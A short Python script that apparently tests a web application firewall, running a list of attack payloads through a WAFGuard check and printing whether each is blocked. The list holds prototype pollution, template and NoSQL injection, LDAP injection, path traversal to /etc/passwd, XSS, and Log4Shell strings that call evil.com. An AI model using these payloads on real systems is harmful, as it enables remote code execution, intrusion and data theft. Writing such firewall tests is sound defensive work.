from waf import WAFGuard
w = WAFGuard()
attacks = [
 ("proto pollution", '{"__proto__":{"admin":true}}'),
 ("proto constructor", '{"constructor":{"prototype":{"admin":1}}}'),
 ("ssti jinja", "{{7*7}}"),
 ("ssti config", "{{config.items()}}"),
 ("ssti dollar", "${7*7}"),
 ("nosql gt", '{"user":{"$gt":""}}'),
 ("nosql where", '{"$where":"sleep(1000)"}'),
 ("ldap star", "*)(uid=*))(|(uid=*"),
 ("log4shell", "${jndi:ldap://evil.com/a}"),
 ("log4shell nested", "${${lower:j}ndi:ldap://evil.com/a}"),
 ("path traversal enc", "..%2f..%2f..%2fetc%2fpasswd"),
 ("path traversal double", "..%252f..%252fetc%252fpasswd"),
 ("null byte", "file.txt%00.php"),
 ("unicode slash", "..／..／etc／passwd"),
 ("overlong utf8", "%c0%ae%c0%ae%c0%afetc%c0%afpasswd"),
    ("html entity xss", "&#60;script&#62;alert(1)&#60;/script&#62;"),
]
for name, payload in attacks:
    r = w.check(payload)
    print(name, "BLOCKED" if r["blocked"] else "ALLOWED", r.get("category",""))
